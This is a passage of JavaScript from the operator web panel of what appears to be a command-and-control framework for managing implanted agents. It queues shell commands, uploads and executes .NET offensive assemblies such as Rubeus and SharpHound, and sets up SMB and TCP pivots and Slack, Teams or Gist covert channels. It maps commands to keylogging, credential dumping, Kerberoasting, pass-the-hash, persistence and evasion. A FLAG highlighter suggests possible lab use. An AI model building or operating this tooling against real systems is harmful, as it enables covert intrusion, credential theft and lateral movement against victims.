      return '<div style="background:var(--bg-card);border:1px solid var(--border);border-radius:var(--radius-lg);overflow:hidden">' +
      '<div style="padding:12px 16px;border-bottom:1px solid var(--border);display:flex;justify-content:space-between;align-items:center">' +
      '<div><span style="font-size:16px">'+(typeIcons[l.type]||'📋')+'</span> <strong style="color:'+(typeColors[l.type]||'var(--text-primary)')+'">'+l.type.toUpperCase()+'</strong></div>' +
      '<div style="font-size:11px;color:var(--text-muted)">'+l.agent+' · '+l.time+'</div></div>' +
      '<div style="padding:8px 16px;font-size:11px;color:var(--text-secondary);font-family:monospace">'+l.command+'</div>' +
      content +
      '<div style="padding:6px 16px;font-size:10px;color:var(--text-muted);border-top:1px solid var(--border)">'+l.size+' bytes</div></div>';
    }).join('');
  } catch(e) { grid.innerHTML = '<div style="color:var(--red);">'+e.message+'</div>'; }
}

// ──── Command Templates ────
async function loadTemplates() {
  const list = document.getElementById('template-list');
  if (!list) return;
  try {
    const templates = await fetchJ('/api/templates');
    list.innerHTML = templates.map((t,i) =>
      '<div style="background:var(--bg-input);border:1px solid var(--border);border-radius:var(--radius);padding:14px;margin-bottom:8px">' +
      '<div style="display:flex;justify-content:space-between;align-items:center;margin-bottom:8px">' +
      '<div><strong style="color:var(--accent-light)">'+t.name+'</strong> <span style="font-size:10px;color:var(--text-muted);background:var(--bg-hover);padding:2px 6px;border-radius:4px;margin-left:6px">'+t.category+'</span></div>' +
      '<button class="qbtn" onclick="runTemplate('+i+')" style="font-size:11px;padding:4px 12px;background:var(--accent-glow);color:var(--accent-light)">Run All</button></div>' +
      '<div style="font-family:monospace;font-size:11px;color:var(--text-secondary);line-height:1.8">' +
      t.commands.map(c => '<div style="padding:2px 0">$ '+c+'</div>').join('') + '</div></div>'
    ).join('');
  } catch(e) { list.innerHTML = '<div style="color:var(--red)">'+e.message+'</div>'; }
}

async function runTemplate(idx) {
  const agent = document.getElementById('agent-select').value;
  if (!agent) { alert('Select an agent in the Terminal tab first'); return; }
  const templates = await fetchJ('/api/templates');
  const t = templates[idx];
  if (!t) return;
  nav('terminal');
  for (const cmd of t.commands) {
    const parts = cmd.split(' ');
    const command = parts[0];
    const args = parts.slice(1).join(' ');
    await fetch('/api/cmd', {method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify({agent:agent, command:command, args:args})});
    termLog('system', '→ ' + cmd);
    await new Promise(r => setTimeout(r, 500));
  }
  termLog('success', '✓ Template "'+t.name+'" executed ('+t.commands.length+' commands)');
}

// ──── MITRE ATT&CK Mapping ────
const mitreMap = [
  {id:'T1059',name:'Command & Scripting',commands:['shell','ps']},
  {id:'T1082',name:'System Information',commands:['sysinfo']},
  {id:'T1113',name:'Screen Capture',commands:['screenshot']},
  {id:'T1005',name:'Data from Local System',commands:['download']},
  {id:'T1056.001',name:'Keylogging',commands:['keylog']},
  {id:'T1003',name:'OS Credential Dumping',commands:['creds','ad-dump-sam','ad-dump-lsa']},
  {id:'T1558',name:'Kerberoasting',commands:['ad-kerberoast','ad-asreproast']},
  {id:'T1021',name:'Remote Services',commands:['ad-psexec','ad-wmi','ad-winrm','pivot']},
  {id:'T1134',name:'Access Token Manipulation',commands:['token']},
  {id:'T1547',name:'Boot/Logon Autostart',commands:['persist']},
  {id:'T1572',name:'Protocol Tunneling',commands:['socks','portfwd']},
  {id:'T1562',name:'Impair Defenses',commands:['evasion']},
  {id:'T1557',name:'LLMNR/NBT-NS Poisoning',commands:['ad-pass-the-hash']},
  {id:'T1069',name:'Permission Groups Discovery',commands:['ad-enum-groups','ad-enum-admins']},
  {id:'T1018',name:'Remote System Discovery',commands:['ad-enum-computers']},
  {id:'T1033',name:'System Owner/User Discovery',commands:['ad-enum-users']},
];

function renderMitre() {
  const el = document.getElementById('mitre-map');
  if (!el) return;
  el.innerHTML = mitreMap.map(m =>
    '<div style="background:var(--bg-input);border:1px solid var(--border);border-radius:6px;padding:8px 10px">' +
    '<div style="font-size:10px;color:var(--cyan);font-weight:600">'+m.id+'</div>' +
    '<div style="font-size:11px;color:var(--text-primary);margin-top:2px">'+m.name+'</div>' +
    '<div style="font-size:10px;color:var(--text-muted);margin-top:3px;font-family:monospace">'+m.commands.join(', ')+'</div></div>'
  ).join('');
}

// ──── Auto-Tasks ────
async function loadAutoTasks() {
  const list = document.getElementById('autotask-list');
  if (!list) return;
  try {
    const tasks = await fetchJ('/api/autotasks');
    if (tasks.length === 0) {
      list.innerHTML = '<div style="color:var(--text-muted);font-size:12px;text-align:center;padding:12px">No auto-tasks configured. New agents will check in without running any commands.</div>';
      return;
    }
    list.innerHTML = tasks.map((t,i) =>
      '<div style="display:flex;align-items:center;justify-content:space-between;padding:8px 12px;background:var(--bg-input);border:1px solid var(--border);border-radius:6px;margin-bottom:4px">' +
      '<span style="font-family:monospace;font-size:12px;color:var(--text-primary)">'+t.command+' '+t.args+'</span>' +
      '<button class="qbtn" onclick="removeAutoTask('+i+')" style="color:var(--red);font-size:10px;padding:3px 8px">✕</button></div>'
    ).join('');
  } catch(e) {}
}

async function addAutoTask() {
  const cmd = document.getElementById('at-cmd').value;
  const args = document.getElementById('at-args').value;
  await fetch('/api/autotasks', {method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify({action:'add', command:cmd, args:args})});
  document.getElementById('at-args').value = '';
  loadAutoTasks();
}

async function removeAutoTask(idx) {
  await fetch('/api/autotasks', {method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify({action:'remove', index:idx})});
  loadAutoTasks();
}

// ──── Audit Log ────
async function loadAuditLog() {
  const table = document.getElementById('audit-table');
  if (!table) return;
  try {
    const log = await fetchJ('/api/auditlog');
    if (log.length === 0) {
      table.innerHTML = '<tr><td colspan="5" style="text-align:center;color:var(--text-muted);padding:24px">No operations logged yet. Send commands to agents to populate the audit trail.</td></tr>';
      return;
    }
    table.innerHTML = log.slice().reverse().map(e =>
      '<tr><td style="font-family:monospace;font-size:12px;color:var(--text-muted)">'+e.time+'</td>' +
      '<td style="color:var(--accent-light);font-weight:600">'+e.operator+'</td>' +
      '<td>'+e.agent+'</td>' +
      '<td><span style="color:var(--cyan);font-size:11px;font-weight:600;text-transform:uppercase">'+e.action+'</span></td>' +
      '<td style="font-family:monospace;font-size:12px;max-width:300px;overflow:hidden;text-overflow:ellipsis;white-space:nowrap">'+e.detail+'</td></tr>'
    ).join('');
  } catch(e) {}
}

// ──── Agent Rename ────
async function renameAgent(agentName) {
  const newName = prompt('Rename agent "'+agentName+'" to:');
  if (!newName || !newName.trim()) return;
  await fetch('/api/agent/rename', {method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify({agent:agentName, new_name:newName.trim()})});
  refreshAll();
}

async function tagAgent(agentName) {
  // Find current tags from cached agent list
  const cur = (window._cachedAgents||[]).find(a => a.name === agentName);
  const curTags = cur && cur.tags ? cur.tags.join(', ') : '';
  const input = prompt('Tags for "'+agentName+'" (comma-separated, e.g. "pivot, dc, red-team"):',  curTags);
  if (input === null) return; // cancelled
  // Normalise: lowercase, trim, dedupe
  const tags = [...new Set(input.split(',').map(t => t.trim().toLowerCase()).filter(Boolean))].join(',');
  await fetch('/api/agent/tags', {method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify({agent:agentName, tags:tags})});
  refreshAll();
}

// ──── Colored Terminal Output ────
function colorizeOutput(text) {
  if (!text) return '';
  // Escape HTML first to prevent XSS
  text = text.replace(/&/g,'&amp;').replace(/</g,'&lt;').replace(/>/g,'&gt;');
  return text
    .replace(/\b(error|failed|denied|not found|refused|timeout)\b/gi, '<span style="color:var(--red)">$1</span>')
    .replace(/\b(success|ok|active|running|complete|found)\b/gi, '<span style="color:var(--green)">$1</span>')
    .replace(/\b(warning|deprecated|caution)\b/gi, '<span style="color:var(--yellow)">$1</span>')
    .replace(/(FLAG\{[^}]+\})/g, '<span style="color:#f59e0b;font-weight:bold;background:rgba(245,158,11,0.1);padding:1px 4px;border-radius:3px">$1</span>')
    .replace(/(\b\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}(?:\/\d{1,2})?)/g, '<span style="color:var(--cyan)">$1</span>')
    .replace(/((?:^|[ \t])(\/[\w\/._-]{3,}))/gm, '<span style="color:var(--accent-light)">$1</span>');
}

// ──── Engagement Notes (Global) ────
let engagementNotes = localStorage.getItem('phantom-engagement-notes') || '';

function saveEngagementNotes() {
  const el = document.getElementById('engagement-notes-text');
  if (el) {
    engagementNotes = el.value;
    localStorage.setItem('phantom-engagement-notes', engagementNotes);
  }
}

// ──── Agent Session Tabs ────
var agentTerminals = {}; // agentName → {html: termBody HTML}

function updateAgentTabs(agents) {
  var tabs = document.getElementById('agent-tabs');
  if (!tabs) return;
  var activeAgents = agents.filter(function(a) { return a.status === 'active'; })
    .sort(function(a,b) { return a.name.localeCompare(b.name); });
  var currentAgent = currentTermAgent || document.getElementById('agent-select').value;

  // Only rebuild tabs when the agent list actually changes
  var tabKey = activeAgents.map(function(a) { return a.name; }).join(',');
  if (tabKey !== window._lastTabKey) {
    window._lastTabKey = tabKey;
    var html = '<span style="color:var(--text-muted);font-size:11px;padding:6px 0;margin-right:6px">SESSIONS:</span>';
    activeAgents.forEach(function(a) {
      var osIcon = a.os === 'windows' ? '🪟' : (a.os === 'android' ? '📱' : (a.os === 'ios' ? '🍎' : '🐧'));
      html += '<button data-agent="' + a.name + '" onclick="switchAgentTab(\'' + a.name + '\')" style="border-radius:6px;padding:4px 12px;cursor:pointer;font-size:11px;display:flex;align-items:center;gap:4px">' +
        osIcon + ' ' + a.name + ' <span style="font-size:9px;color:var(--text-muted)">(' + a.hostname + ')</span></button>';
    });
    if (activeAgents.length === 0) {
      html += '<span style="color:var(--text-muted);font-size:11px;padding:6px">No active agents</span>';
    }
    tabs.innerHTML = html;
  }

  // Update active highlight in-place without rebuilding
  var buttons = tabs.querySelectorAll('button[data-agent]');
  buttons.forEach(function(btn) {
    var isActive = btn.getAttribute('data-agent') === currentAgent;
    btn.style.background = isActive ? 'var(--accent-glow)' : 'var(--bg-input)';
    btn.style.color = isActive ? 'var(--accent-light)' : 'var(--text-secondary)';
    btn.style.border = isActive ? '1px solid var(--accent)' : '1px solid var(--border)';
  });
}

function switchAgentTab(agentName) {
  // Save current terminal content
  var currentAgent = document.getElementById('agent-select').value;
  if (currentAgent) {
    agentTerminals[currentAgent] = { html: document.getElementById('term-body').innerHTML };
  }

  // Switch agent
  document.getElementById('agent-select').value = agentName;
  onAgentSelect();

  // Restore terminal content for this agent
  if (agentTerminals[agentName]) {
    document.getElementById('term-body').innerHTML = agentTerminals[agentName].html;
  } else {
    document.getElementById('term-body').innerHTML = '<div class="term-info">Session started with ' + agentName + '</div>';
  }

  // Update tabs highlight
  if (window._cachedAgents) updateAgentTabs(window._cachedAgents);
}

// ──── Terminal Assembly & Upload (below terminal) ────
function termAsmFileSelected(input) {
  var dz = document.getElementById('term-asm-dropzone');
  if (input.files && input.files[0]) {
    dz.innerHTML = '<span style="color:#10b981">⚡ ' + input.files[0].name + ' (' + Math.round(input.files[0].size/1024) + 'KB)</span>';
  }
}

function termUploadFileSelected(input) {
  var dz = document.getElementById('term-upload-dropzone');
  if (input.files && input.files[0]) {
    dz.innerHTML = '<span style="color:#10b981">📄 ' + input.files[0].name + ' (' + Math.round(input.files[0].size/1024) + 'KB)</span>';
  }
}

// .NET Assembly tab switcher
function asmTab(tab) {
  ['seatbelt','rubeus','sharphound','misc'].forEach(t => {
    const btn = document.getElementById('asmt-'+t);
    const panel = document.getElementById('asmq-'+t);
    const active = t === tab;
    if (btn) {
      btn.style.background = active ? 'rgba(234,179,8,0.15)' : 'var(--bg-input)';
      btn.style.borderColor = active ? 'rgba(234,179,8,0.5)' : 'var(--border)';
      btn.style.color = active ? '#ca8a04' : 'var(--text-muted)';
      btn.style.fontWeight = active ? '600' : '400';
    }
    if (panel) panel.style.display = active ? 'flex' : 'none';
  });
}

function setAsmArg(val) { document.getElementById('term-asm-args').value = val; }
function setUploadPath(val) { document.getElementById('term-upload-path').value = val; }

// Upload drag & drop
function uploadDropHandler(e) {
  e.preventDefault();
  const dt = e.dataTransfer;
  if (dt.files && dt.files[0]) {
    document.getElementById('term-upload-file').files = dt.files;
    uploadFileSelected();
  }
  e.currentTarget.style.borderColor = 'var(--border)';
}

function uploadFileSelected() {
  const f = document.getElementById('term-upload-file').files[0];
  if (!f) return;
  const label = document.getElementById('upload-drop-label');
  const badge = document.getElementById('upload-status-badge');
  if (label) label.innerHTML = '<span style="color:var(--green)">📄 ' + f.name + ' <span style="color:var(--text-muted)">(' + (f.size > 1048576 ? (f.size/1048576).toFixed(1)+'MB' : Math.round(f.size/1024)+'KB') + ')</span></span>';
  if (badge) { badge.textContent = 'FILE READY'; badge.style.background='rgba(34,197,94,0.12)'; badge.style.color='#16a34a'; badge.style.borderColor='rgba(34,197,94,0.3)'; }
}

// Pivot tab switcher
function pivotTab(tab) {
  ['smb','tcp'].forEach(t => {
    const btn = document.getElementById('pivot-tab-'+t);
    const panel = document.getElementById('pivot-panel-'+t);
    const active = t === tab;
    if (btn) {
      btn.style.background = active ? 'rgba(34,197,94,0.15)' : 'var(--bg-input)';
      btn.style.color = active ? '#16a34a' : 'var(--text-muted)';
      btn.style.fontWeight = active ? '600' : '400';
    }
    if (panel) panel.style.display = active ? 'block' : 'none';
  });
}

async function termExecuteAssembly() {
  var agent = document.getElementById('agent-select').value;
  var fileInput = document.getElementById('term-asm-file');
  var args = document.getElementById('term-asm-args').value.trim();
  var customPath = document.getElementById('term-asm-path').value.trim();

  if (!agent) { termLog('error', '✗ Select an agent first'); return; }
  if (!fileInput || !fileInput.files || !fileInput.files[0]) { termLog('error', '✗ Select a .NET assembly file first'); return; }

  var file = fileInput.files[0];
  var remotePath;
  if (customPath) {
    remotePath = customPath.endsWith('\\') || customPath.endsWith('/') ? customPath + file.name : customPath + '\\' + file.name;
  } else {
    remotePath = 'C:\\Windows\\Temp\\' + file.name;
  }

  termLog('system', '⚡ Uploading ' + file.name + ' (' + Math.round(file.size/1024) + 'KB) to ' + agent + '...');

  // Upload
  var formData = new FormData();
  formData.append('agent', agent);
  formData.append('file', file);
  formData.append('remote_path', remotePath);

  try {
    var resp = await fetch('/api/upload-to-agent', {method:'POST', body:formData});
    var data = await resp.json();
    if (data.error) { termLog('error', '✗ Upload failed: ' + data.error); return; }
    termLog('success', '✓ Uploaded to ' + remotePath);
  } catch(e) { termLog('error', '✗ Upload error: ' + e.message); return; }

  // Execute
  termLog('system', '⚡ Executing: assembly ' + remotePath + ' ' + args);
  var cmdArgs = remotePath + (args ? ' ' + args : '');
  try {
    var resp2 = await fetch('/api/cmd', {method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify({agent:agent, command:'assembly', args:cmdArgs})});
    var data2 = await resp2.json();
    if (data2.error) { termLog('error', '✗ ' + data2.error); return; }
    termLog('success', '✓ Assembly task queued (ID: ' + data2.task_id.substring(0,8) + ') — waiting for agent check-in...');

    // Poll for result
    for (var i = 0; i < 15; i++) {
      await new Promise(function(r) { setTimeout(r, 4000); });
      var detail = await fetchJ('/api/agent/' + agent);
      if (detail.tasks) {
        for (var t = 0; t < detail.tasks.length; t++) {
          var task = detail.tasks[t];
          if (data2.task_id.startsWith(task.id) || task.id.startsWith(data2.task_id.substring(0,8))) {
            if (task.status !== 'pending' && task.status !== 'sent') {
              if (task.output) { termLog('output', task.output); }
              if (task.error) { termLog('error', task.error); }
              return;
            }
          }
        }
      }
    }
    termLog('info', 'Timeout — check agent task history');
  } catch(e) { termLog('error', '✗ ' + e.message); }
}

async function termUploadFile() {
  var agent = document.getElementById('agent-select').value;
  var fileInput = document.getElementById('term-upload-file');
  var remotePath = document.getElementById('term-upload-path').value.trim();

  if (!agent) { termLog('error', '✗ Select an agent first'); return; }
  if (!fileInput || !fileInput.files || !fileInput.files[0]) { termLog('error', '✗ Select a file first'); return; }

  var file = fileInput.files[0];
  if (!remotePath) { remotePath = 'C:\\Windows\\Temp\\' + file.name; }

  termLog('system', '📤 Uploading ' + file.name + ' → ' + remotePath);

  var formData = new FormData();
  formData.append('agent', agent);
  formData.append('file', file);
  formData.append('remote_path', remotePath);

  try {
    var resp = await fetch('/api/upload-to-agent', {method:'POST', body:formData});
    var data = await resp.json();
    if (data.error) { termLog('error', '✗ ' + data.error); return; }
    termLog('success', '✓ Upload queued: ' + remotePath + ' (' + data.size + ' bytes, task: ' + data.task_id.substring(0,8) + ')');
  } catch(e) { termLog('error', '✗ ' + e.message); }
}

// ──── SMB Pivot Control ────
async function sendPivotCmd(action) {
  var agent = document.getElementById('agent-select').value;
  if (!agent) { document.getElementById('pivot-result').textContent = '✗ Select an agent first'; return; }
  var pipeName = document.getElementById('pivot-pipe-name').value.trim() || 'msupdate';
  var args = action === 'start' ? 'start ' + pipeName : action;
  var el = document.getElementById('pivot-result');
  el.style.color = 'var(--text-muted)';
  el.textContent = '⏳ Sending pivot ' + action + '...';
  try {
    var resp = await fetch('/api/cmd', {method:'POST', headers:{'Content-Type':'application/json'},
      body: JSON.stringify({agent: agent, command: 'pivot', args: args})});
    var data = await resp.json();
    if (data.error) { el.style.color='var(--red)'; el.textContent='✗ '+data.error; return; }
    el.style.color = 'var(--text-muted)';
    el.textContent = '⏳ Task queued: ' + data.task_id.substring(0,8) + '\nWaiting for result...';
    // Poll for result
    var tid = data.task_id;
    for (var i = 0; i < 20; i++) {
      await new Promise(r => setTimeout(r, 1500));
      var tr = await fetch('/api/tasks'); var tdata = await tr.json();
      var task = tdata.find(t => t.id === tid);
      if (task && task.status === 'complete') {
        el.style.color = 'var(--green)';
        el.textContent = task.output || '[done]';
        return;
      }
      if (task && task.status === 'error') {
        el.style.color = 'var(--red)';
        el.textContent = '✗ ' + (task.error || task.output);
        return;
      }
    }
    el.textContent = '⏳ Still running — check Tasks tab for output';
  } catch(e) { el.style.color='var(--red)'; el.textContent='✗ '+e.message; }
}

// ──── TCP Pivot Control ────
async function sendTCPPivotCmd(action) {
  var agent = document.getElementById('agent-select').value;
  var el = document.getElementById('pivot-result');
  if (!agent) { el.textContent = '✗ Select an agent first'; return; }
  var addr = document.getElementById('pivot-tcp-addr').value.trim() || '4444';
  var args = action === 'tcp-start' ? 'tcp-start ' + addr : action;
  el.style.color = 'var(--text-muted)';
  el.textContent = '⏳ Sending TCP pivot ' + action + '...';
  try {
    var resp = await fetch('/api/cmd', {method:'POST', headers:{'Content-Type':'application/json'},
      body: JSON.stringify({agent: agent, command: 'pivot', args: args})});
    var data = await resp.json();
    if (data.error) { el.style.color='var(--red)'; el.textContent='✗ '+data.error; return; }
    el.style.color = 'var(--text-muted)';
    el.textContent = '⏳ Task queued — waiting for result...';
    var tid = data.task_id;
    for (var i = 0; i < 20; i++) {
      await new Promise(r => setTimeout(r, 1500));
      var tr = await fetch('/api/tasks'); var tdata = await tr.json();
      var task = tdata.find(t => t.id === tid);
      if (task && task.status === 'complete') { el.style.color='var(--green)'; el.textContent=task.output||'[done]'; return; }
      if (task && task.status === 'error') { el.style.color='var(--red)'; el.textContent='✗ '+(task.error||task.output); return; }
    }
    el.textContent = '⏳ Still running — check Tasks tab';
  } catch(e) { el.style.color='var(--red)'; el.textContent='✗ '+e.message; }
}

function selectExChannel(val) {
  document.getElementById('exchannel-name').value = val;
  ['slack','teams','gist'].forEach(c => {
    const card = document.getElementById('exc-card-'+c);
    if (!card) return;
    const active = c === val;
    card.style.border = active ? '2px solid rgba(56,189,248,0.5)' : '1px solid var(--border)';
    card.style.background = active ? 'rgba(56,189,248,0.08)' : 'var(--bg-input)';
    card.querySelector('span:nth-child(2)').style.color = active ? '#0ea5e9' : 'var(--text-muted)';
  });
}

// ──── ExC2 Channel Control ────
async function sendExChannelCmd(action) {
  var name = document.getElementById('exchannel-name').value;
  var el = document.getElementById('exchannel-result');
  el.style.color = 'var(--text-muted)';
  el.textContent = '⏳ ' + action + 'ing ' + name + ' channel...';
  try {
    var resp = await fetch('/api/exchannel/' + action, {method:'POST',
      headers:{'Content-Type':'application/json'},
      body: JSON.stringify({name: name})});
    var data = await resp.json();
    if (data.error) { el.style.color='var(--red)'; el.textContent='✗ '+data.error; return; }
    el.style.color = 'var(--green)';
    el.textContent = '[+] Channel ' + name + ': ' + action + 'ed';
  } catch(e) { el.style.color='var(--red)'; el.textContent='✗ '+e.message; }
}

async function loadExChannels() {
  var el = document.getElementById('exchannel-result');
  try {
    var resp = await fetch('/api/exchannel/list');
    var data = await resp.json();
    if (!data || data.length === 0) { el.style.color='var(--text-muted)'; el.textContent='No channels registered'; return; }
    el.style.color = 'var(--green)';
    el.textContent = data.map(c => (c.running ? '▶ ' : '■ ') + c.name).join('\n');
  } catch(e) { el.style.color='var(--red)'; el.textContent='✗ '+e.message; }
}

// ──── .NET Assembly Execution (Settings page — kept for backward compat) ────
function asmFileSelected(input) {
  var dz = document.getElementById('asm-dropzone');
  if (input.files && input.files[0]) {
    var f = input.files[0];
    dz.innerHTML = '<div style="color:#10b981;font-size:13px">⚡ ' + f.name + ' (' + Math.round(f.size/1024) + 'KB)</div>';
  }
}

function setAsmArgs(args) {
  document.getElementById('asm-args').value = args;
  document.getElementById('asm-inline-args').value = args;
}

async function executeAssemblyUpload() {
  var agent = document.getElementById('asm-agent').value;
  var fileInput = document.getElementById('asm-file');
  var args = document.getElementById('asm-args').value.trim();
  var result = document.getElementById('asm-upload-result');

  if (!agent) { alert('Select an agent first'); return; }
  if (!fileInput || !fileInput.files || fileInput.files.length === 0) { alert('Select a .NET assembly file first'); return; }

  var file = fileInput.files[0];
  var remotePath = 'C:\\Users\\Public\\' + file.name;

  result.innerHTML = '<span style="color:#f59e0b;">Step 1/2: Uploading ' + file.name + ' to agent...</span>';

  // Step 1: Upload file to agent
  var formData = new FormData();
  formData.append('agent', agent);
  formData.append('file', file);
  formData.append('remote_path', remotePath);

  try {
    var uploadResp = await fetch('/api/upload-to-agent', {method:'POST', body:formData});
    var uploadData = await uploadResp.json();
    if (uploadData.error) {
      result.innerHTML = '<span style="color:#ef4444;">Upload failed: ' + uploadData.error + '</span>';
      return;
    }
    result.innerHTML = '<span style="color:#f59e0b;">Step 2/2: Executing assembly...</span>';
  } catch(e) {
    result.innerHTML = '<span style="color:#ef4444;">Upload error: ' + e.message + '</span>';
    return;
  }

  // Step 2: Execute the uploaded assembly
  var cmdArgs = remotePath + (args ? ' ' + args : '');
  try {
    var resp = await fetch('/api/cmd', {
      method:'POST',
      headers:{'Content-Type':'application/json'},
      body: JSON.stringify({agent:agent, command:'assembly', args:cmdArgs})
    });
    var data = await resp.json();
    if (data.error) {
      result.innerHTML = '<span style="color:#ef4444;">' + data.error + '</span>';
      return;
    }
    result.innerHTML = '<span style="color:#10b981;">Assembly uploaded and queued (task: ' + data.task_id.substring(0,8) + '). Check terminal for output.</span>';
  } catch(e) {
    result.innerHTML = '<span style="color:#ef4444;">' + e.message + '</span>';
  }
}

async function executeAssemblyInline() {
  const agent = document.getElementById('asm-inline-agent').value;
  const b64 = document.getElementById('asm-b64').value.trim();
  const args = document.getElementById('asm-inline-args').value.trim();
  const result = document.getElementById('asm-inline-result');

  if (!agent) { alert('Select an agent'); return; }
  if (!b64) { alert('Paste base64-encoded assembly'); return; }

  result.innerHTML = '<span style="color:var(--yellow)">Executing...</span>';

  const cmdArgs = 'inline ' + b64 + (args ? ' ' + args : '');
  try {
    const resp = await fetch('/api/cmd', {
      method:'POST', headers:{'Content-Type':'application/json'},
      body: JSON.stringify({agent:agent, command:'assembly', args:cmdArgs})
    });
    const data = await resp.json();
    if (data.error) { result.innerHTML = '<span style="color:var(--red)">'+data.error+'</span>'; return; }
    result.innerHTML = '<span style="color:var(--green)">Assembly queued (task: '+data.task_id.substring(0,8)+'). Check terminal for output.</span>';
  } catch(e) { result.innerHTML = '<span style="color:var(--red)">'+e.message+'</span>'; }
}

// Populate assembly agent selectors
function updateAsmAgents(agents) {
  ['asm-agent','asm-inline-agent'].forEach(id => {
    const sel = document.getElementById(id);
    if (!sel) return;
    const cur = sel.value;
    sel.innerHTML = '<option value="">Select agent...</option>' + agents.filter(a=>a.status==='active').map(a =>
      '<option value="'+escHtml(a.name)+'" '+(a.name===cur?'selected':'')+'>'+escHtml(a.name)+' ('+escHtml(a.hostname)+')</option>'
    ).join('');
  });
}

// ──── API Key Management ────
async function createAPIKey() {
  const name = document.getElementById('apikey-name').value.trim() || 'api-key';
  const resp = await fetch('/api/keys', {method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify({action:'create', name:name})});
  const data = await resp.json();
  if (data.key) {
    document.getElementById('apikey-result').innerHTML =
      '<div style="background:var(--bg-input);border:1px solid var(--green);border-radius:var(--radius);padding:12px;margin-bottom:8px">' +
      '<div style="font-size:11px;color:var(--green);margin-bottom:4px">Key created — copy it now (shown only once)</div>' +
      '<code style="font-size:13px;word-break:break-all;color:var(--text-primary)">' + data.key + '</code>' +
      '<div style="margin-top:8px;font-size:11px;color:var(--text-muted)">Usage: curl -H "X-API-Key: ' + data.key + '" http://localhost:3000/api/agents</div></div>';
    document.getElementById('apikey-name').value = '';
    loadAPIKeys();
  }
}
async function loadAPIKeys() {
  const list = document.getElementById('apikey-list');
  if (!list) return;
  const keys = await fetchJ('/api/keys');
  if (!keys || keys.length === 0) { list.innerHTML = '<div style="color:var(--text-muted);font-size:12px;text-align:center;padding:12px">No API keys</div>'; return; }
  list.innerHTML = keys.map(k =>
    '<div style="display:flex;justify-content:space-between;align-items:center;padding:8px;background:var(--bg-input);border:1px solid var(--border);border-radius:6px;margin-bottom:4px">' +
    '<div><span style="font-weight:600;font-size:12px">'+k.name+'</span> <code style="font-size:10px;color:var(--text-muted)">'+k.key+'</code>' +
    '<div style="font-size:10px;color:var(--text-muted)">Created: '+k.created_at+' | Last used: '+(k.last_used||'never')+' | Requests: '+k.requests+'</div></div>' +
    '<button class="qbtn" onclick="revokeAPIKey(\''+k.key+'\')" style="color:var(--red);font-size:10px;padding:3px 8px">Revoke</button></div>'
  ).join('');
}
async function revokeAPIKey(key) {
  if (!confirm('Revoke this API key?')) return;
  await fetch('/api/keys', {method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify({action:'revoke', key:key})});
  loadAPIKeys();
}

// ──── Task Queue ────
async function loadTaskQueue() {
  const table = document.getElementById('taskqueue-table');
  if (!table) return;
  const tasks = await fetchJ('/api/taskqueue');
  if (!tasks || tasks.length === 0) {
    table.innerHTML = '<tr><td colspan="5" style="text-align:center;color:var(--text-muted);padding:20px">No pending tasks — all commands have been executed</td></tr>';
    return;
  }
  table.innerHTML = tasks.map(t =>
    '<tr><td style="font-weight:600">'+escHtml(t.agent)+'</td><td style="color:var(--cyan)">'+t.type+'</td>' +
    '<td style="font-family:monospace;font-size:11px">'+t.args+'</td>' +
    '<td>'+badge(t.status)+'</td><td style="color:var(--text-muted);font-size:11px">'+t.created+'</td></tr>'
  ).join('');
}

// ──── File Upload to Agent ────
function updateDropzone(input) {
  const dz = document.getElementById('upload-dropzone');
  if (input.files.length > 0) {
    const f = input.files[0];
    dz.innerHTML = '<div style="color:var(--green);font-size:13px">📄 ' + f.name + ' (' + (f.size/1024).toFixed(1) + ' KB)</div>';
  }
}
async function uploadToAgent() {
  const agent = document.getElementById('upload-agent').value;
  const file = document.getElementById('upload-file').files[0];
  const remotePath = document.getElementById('upload-path').value;
  const result = document.getElementById('upload-result');

  if (!agent) { alert('Select an agent'); return; }
  if (!file) { alert('Select a file'); return; }

  result.innerHTML = '<span style="color:var(--yellow)">Uploading...</span>';

  const formData = new FormData();
  formData.append('agent', agent);
  formData.append('file', file);
  if (remotePath) formData.append('remote_path', remotePath);

  try {
    const resp = await fetch('/api/upload-to-agent', {method:'POST', body:formData});
    const data = await resp.json();
    if (data.error) { result.innerHTML = '<span style="color:var(--red)">'+data.error+'</span>'; return; }
    result.innerHTML = '<span style="color:var(--green)">Uploaded: '+data.remote_path+' ('+data.size+' bytes, task: '+data.task_id.substring(0,8)+')</span>';
  } catch(e) { result.innerHTML = '<span style="color:var(--red)">'+e.message+'</span>'; }
}
// Populate upload agent selector
function updateUploadAgents(agents) {
  const sel = document.getElementById('upload-agent');
  if (!sel) return;
  const cur = sel.value;
  sel.innerHTML = '<option value="">Select agent...</option>' + agents.filter(a=>a.status==='active').map(a =>
    '<option value="'+escHtml(a.name)+'" '+(a.name===cur?'selected':'')+'>'+escHtml(a.name)+' ('+escHtml(a.hostname)+')</option>'
  ).join('');
}

// ──── Agent Health Chart ────
let healthHistory = {};
function drawHealthChart(agents) {
  const canvas = document.getElementById('health-chart');
  if (!canvas) return;
  const ctx = canvas.getContext('2d');
  const dpr = window.devicePixelRatio || 1;
  const w = canvas.parentElement.clientWidth;
  const h = 200;
  canvas.width = w*dpr; canvas.height = h*dpr;
  canvas.style.width = w+'px'; canvas.style.height = h+'px';
  ctx.scale(dpr,dpr);
  ctx.clearRect(0,0,w,h);

  // Track check-in counts over time
  const now = Date.now();
  agents.forEach(a => {
    if (!healthHistory[a.name]) healthHistory[a.name] = [];
    const isActive = a.status === 'active' ? 1 : 0;
    healthHistory[a.name].push({t:now, v:isActive});
    if (healthHistory[a.name].length > 30) healthHistory[a.name].shift();
  });

  // Draw axes
  ctx.strokeStyle = 'rgba(42,48,80,0.5)'; ctx.lineWidth = 1;
  ctx.beginPath(); ctx.moveTo(40,10); ctx.lineTo(40,h-30); ctx.lineTo(w-10,h-30); ctx.stroke();

  // Labels
  ctx.fillStyle = '#5a6580'; ctx.font = '9px Inter'; ctx.textAlign = 'center';
  ctx.fillText('Agent Check-in Health (last 2 minutes)', w/2, h-5);
  ctx.textAlign = 'right';
  ctx.fillText('Active', 38, 20);
  ctx.fillText('Dead', 38, h-35);

  // Plot each agent
